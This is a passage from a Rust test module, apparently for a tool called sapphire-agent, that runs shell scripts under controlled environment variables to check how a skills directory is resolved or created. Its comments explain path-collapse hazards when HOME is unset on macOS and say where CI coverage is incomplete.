        let stdout = String::from_utf8(out.stdout).unwrap();
        let idx = parse_index(&stdout).unwrap();
        assert_eq!(idx.skills.len(), 2, "stdout was:\n{stdout}");
        assert_eq!(idx.skills[0].name, "brainstorming");
        assert_eq!(idx.skills[0].description, "quoted one");
        assert_eq!(idx.skills[1].name, "local-thing");
    }

    #[test]
    fn the_resolver_reports_absence_rather_than_guessing() {
        let Some(sh) = sh() else { return };
        let tmp = tempfile::tempdir().unwrap();
        let out = Command::new(sh)
            .arg("-c")
            .arg(RESOLVE_AND_INDEX_SH)
            .env("SAPPHIRE_AGENT_SKILLS_DIR", tmp.path().join("nope"))
            .env_remove("APPDATA")
            .env("HOME", tmp.path())
            .env("XDG_DATA_HOME", tmp.path().join("xdg"))
            .output()
            .unwrap();
        assert_eq!(
            String::from_utf8(out.stdout).unwrap().trim(),
            "NO_SKILLS_DIR"
        );
    }

    /// With every base env var unset, `${APPDATA:-}/sapphire-agent/skills`
    /// collapses to `/sapphire-agent/skills`, `${HOME:-}/Library/...`
    /// collapses to `/Library/Application Support/sapphire-agent/skills`,
    /// and the XDG candidate collapses to `/.local/share/sapphire-agent/
    /// skills`. The macOS one is the real danger: `/Library/Application
    /// Support` exists on every macOS install, so a client spawned
    /// without `HOME` could match it and silently resolve to a
    /// system-wide path instead of reporting nothing found. Each
    /// candidate must be skipped because its *base variable* is unset,
    /// not because the assembled string happens to match a known-bad
    /// shape.
    ///
    /// **This can only actually fail on macOS.** The collapsed macOS
    /// path, `/Library/Application Support/sapphire-agent/skills`, is
    /// only a real, pre-existing directory (well, its parent is) on an
    /// actual macOS machine — on Linux and Windows CI none of the three
    /// collapsed candidates exists, so the assertion passes whether or
    /// not the guard this test is pinning is even present. Do not read
    /// a green run of this test on non-macOS CI as coverage of the
    /// thing it is named for.
    #[test]
    fn the_resolver_reports_absence_when_every_base_var_is_unset() {
        let Some(sh) = sh() else { return };
        let out = Command::new(sh)
            .arg("-c")
            .arg(RESOLVE_AND_INDEX_SH)
            .env_remove("SAPPHIRE_AGENT_SKILLS_DIR")
            .env_remove("APPDATA")
            .env_remove("HOME")
            .env_remove("XDG_DATA_HOME")
            .output()
            .unwrap();
        assert_eq!(
            String::from_utf8(out.stdout).unwrap().trim(),
            "NO_SKILLS_DIR",
            "must not silently match a collapsed candidate such as \
             \"/Library/Application Support/sapphire-agent/skills\""
        );
    }

    /// `RESOLVE_OR_CREATE_SH`'s macOS branch has the same collapse
    /// hazard as the resolver above: `-d "${HOME:-}/Library/Application
    /// Support"` with `HOME` unset tests the real, always-present
    /// `/Library/Application Support`. With `HOME` and `APPDATA` both
    /// unset and `XDG_DATA_HOME` pointed at a scratch directory, a fixed
    /// script must skip the macOS branch (guarded on `HOME` being set,
    /// not on `-d`'s result) and fall through to the XDG candidate
    /// rather than the unrelated system path.
    ///
    /// **This can only actually fail on macOS**, for the same reason as
    /// `the_resolver_reports_absence_when_every_base_var_is_unset`
    /// above: `/Library/Application Support` is only a real,
    /// pre-existing directory on an actual macOS machine. On Linux and
    /// Windows CI the unguarded, buggy version of this branch would
    /// have failed its own `-d` test anyway and fallen through to XDG
    /// regardless, so a green run there is not coverage of the guard
    /// this test exists to pin.
    #[test]
    fn resolve_or_create_falls_back_to_xdg_when_home_is_unset() {
        let Some(sh) = sh() else { return };
        let tmp = tempfile::tempdir().unwrap();
        let xdg = tmp.path().join("xdg");
        let out = Command::new(sh)
            .arg("-c")
            .arg(RESOLVE_OR_CREATE_SH)
            .env_remove("SAPPHIRE_AGENT_SKILLS_DIR")
            .env_remove("APPDATA")
            .env_remove("HOME")
            .env("XDG_DATA_HOME", &xdg)
            .output()
            .unwrap();
        let stdout = String::from_utf8(out.stdout).unwrap();
        let dir = parse_resolved_dir(&stdout).unwrap();
        let expected = xdg.join("sapphire-agent").join("skills");
        assert_eq!(
            std::path::Path::new(&dir),
            expected,
            "stdout was:\n{stdout}"
        );
        assert!(expected.is_dir(), "resolver should have created it");
    }

    /// Blocking 1's own regression: candidate 2's *base variable*
    /// (`APPDATA`) is set but the path it names does not exist, while
    /// candidate 4's (`$XDG_DATA_HOME/sapphire-agent/skills`) both is
    /// eligible and already has a real, populated directory on disk —
    /// the shape of "person cloned superpowers by hand into the
    /// XDG-default location, and `%APPDATA%\sapphire-agent\skills` was
    /// simply never created." Before this fix, `RESOLVE_OR_CREATE_SH`
    /// selected on eligibility alone and would have settled on
    /// candidate 2 (and `mkdir -p`'d an empty directory there),
    /// disagreeing with `RESOLVE_AND_INDEX_SH`, which requires the
    /// assembled path to exist and would have found the real checkout
    /// at candidate 4. Both resolvers must now agree.
    ///
    /// `XDG_DATA_HOME` rather than `HOME` carries candidate 4 here
    /// deliberately: `HOME` is one of the environment variables MSYS's
    /// own shell startup can reassert to the real value even after
    /// `env_remove`/`env`, which would make a strict path comparison
    /// against an `env`-supplied `HOME` flaky on a Windows/Git-Bash
    /// host — `resolve_or_create_falls_back_to_xdg_when_home_is_unset`
    /// above avoids the same trap the same way.
    #[test]
    fn both_resolvers_agree_when_a_base_var_is_set_but_its_path_is_absent() {
        let Some(sh) = sh() else { return };
        let tmp = tempfile::tempdir().unwrap();
        let xdg = tmp.path().join("xdg");
        let real = xdg.join("sapphire-agent").join("skills");
        std::fs::create_dir_all(&real).unwrap();
        // Set, but nothing was ever created under it.
        let appdata_base = tmp.path().join("appdata-never-created");

        let index_out = Command::new(sh)
            .arg("-c")
            .arg(RESOLVE_AND_INDEX_SH)
            .env_remove("SAPPHIRE_AGENT_SKILLS_DIR")
            .env("APPDATA", &appdata_base)
            .env_remove("HOME")
            .env("XDG_DATA_HOME", &xdg)
            .output()
            .unwrap();
        let index_stdout = String::from_utf8(index_out.stdout).unwrap();
        let index_dir = parse_index(&index_stdout).unwrap().dir;

        let create_out = Command::new(sh)
            .arg("-c")
            .arg(RESOLVE_OR_CREATE_SH)
            .env_remove("SAPPHIRE_AGENT_SKILLS_DIR")
            .env("APPDATA", &appdata_base)
            .env_remove("HOME")
            .env("XDG_DATA_HOME", &xdg)
            .output()
            .unwrap();
        let create_stdout = String::from_utf8(create_out.stdout).unwrap();
        let create_dir = parse_resolved_dir(&create_stdout).unwrap();

        assert_eq!(
            std::path::Path::new(&index_dir),
            real,
            "the read-only resolver must find the real, hand-made checkout: \
             stdout was:\n{index_stdout}"
        );
        assert_eq!(
            std::path::Path::new(&create_dir),
            real,
            "the create-or-resolve resolver must agree, not mkdir -p a \
             second directory under APPDATA just because that base \
             variable happens to be set: stdout was:\n{create_stdout}"
        );
    }
}
